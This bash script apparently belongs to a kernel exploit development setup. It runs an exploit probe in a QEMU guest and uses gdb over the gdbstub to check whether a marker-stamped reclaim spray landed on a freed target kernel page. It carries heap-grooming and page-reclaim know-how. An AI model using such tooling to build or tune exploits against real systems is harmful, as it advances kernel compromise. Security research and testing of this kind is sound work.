#!/bin/bash
# Decide whether the reclaim spray actually took the target page, by reading the
# page's CONTENTS from outside the guest.
#
# Why contents and not /proc/kpageflags: KPF_SLAB is always 0 on this kernel
# (a full 2 GiB PFN scan found zero slab pages), so flag-based verdicts are
# meaningless here.  The payload is stamped with a known marker, so its presence
# at the target linear address is unambiguous proof that our allocation landed
# on that exact page.
#
# The probe parks for POST_FREE_HOLD_SECONDS after the burst, which is the
# window this script uses.
set -u
cd "$(dirname "$0")/../.." || exit 1
NAME="${1:-verify-marker}"
LOG="work/logs/$NAME.log"
rc=0

rm -f "$LOG"
# The gdbstub port must be free before QEMU starts: a previous run that was
# killed rather than reaped leaves it bound, and QEMU then exits immediately with
# "Failed to find an available port", producing a 2-line log that looks like a
# probe failure.  Wait for it instead of failing.
for _ in $(seq 1 30); do
    ss -tln 2>/dev/null | grep -q ':1247 ' || break
    sleep 2
done

QEMU_DEBUG=1 bash scripts/run-exploit.sh exploit/build/mm_reclaim_probe "$NAME" 900 \
    0xffffffc000000000,0xffffffc080000000 >"work/logs/$NAME.out" 2>&1 &
QP=$!

echo "[mv] waiting for the post-burst hold"
for i in $(seq 1 300); do
    grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null && break
    kill -0 $QP 2>/dev/null || break
    sleep 2
done

if ! grep -aq "RECLAIM_HOLD" "$LOG" 2>/dev/null; then
    echo "[mv] probe never reached the hold"
    grep -aE "^\[(probe|groom|leak|reclaim|ks)\]|MM_LEAKED" "$LOG" | tail -12
    kill $QP 2>/dev/null
    exit 1
fi

LINE=$(grep -a "RECLAIM_HOLD" "$LOG" | tail -1)
PAGEVA=$(echo "$LINE" | sed -n 's/.*page=\(0x[0-9a-f]*\).*/\1/p')
MARKER=$(echo "$LINE" | sed -n 's/.*marker=\(0x[0-9a-f]*\).*/\1/p')
echo "[mv] $(echo "$LINE" | tr -d '\n')"

# The probe already worked out which base makes this address land inside RAM;
# reuse that rather than re-deriving it.
BASE=$(grep -a "\[reclaim\] target base=" "$LOG" | tail -1 |
       sed -n 's/.*base=\(0x[0-9a-f]*\).*/\1/p')
echo "[mv] page=$PAGEVA marker=$MARKER base=$BASE"

if [ -z "$PAGEVA" ] || [ -z "$MARKER" ]; then
    echo "[mv] could not parse RECLAIM_HOLD"
    kill $QP 2>/dev/null
    exit 1
fi

timeout 200 ./toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gdb -q -batch \
    -ex "set \$target_va=$PAGEVA" \
    -ex "set \$marker=$MARKER" \
    -ex 'target remote :1247' \
    -ex 'printf "\n=== target page %#lx ===\n", $target_va' \
    -ex 'x/4gx $target_va' \
    -ex 'printf "\n=== expected marker %#lx ===\n", $marker' \
    -ex 'printf "\n--- verdict ---\n"' \
    -ex 'set $got = *(unsigned long *)$target_va' \
    -ex 'printf "page[0]=%#lx expected=%#lx\n", $got, $marker' \
    -ex 'detach' -ex 'quit' 2>&1 | tail -22 | tee "work/logs/$NAME.rslt"

GOT=$(grep -ao "page\[0\]=0x[0-9a-f]*" "work/logs/$NAME.rslt" | head -1 | sed 's/.*=//')
echo "[mv] page[0]=$GOT marker=$MARKER"
if [ -n "$GOT" ] && [ "$(printf '%d' "$GOT" 2>/dev/null)" = "$(printf '%d' "$MARKER" 2>/dev/null)" ]; then
    echo "[mv] RESULT: MARKER PRESENT -- our allocation owns the target page"
    rc=0
else
    echo "[mv] RESULT: MARKER ABSENT -- the page holds someone else's data"
    rc=1
fi
kill $QP 2>/dev/null
wait $QP 2>/dev/null
# Give the stub a moment to release the port before the next attempt.
for _ in $(seq 1 10); do
    ss -tln 2>/dev/null | grep -q ':1247 ' || break
    sleep 1
done
echo "[mv] done rc=$rc"
exit $rc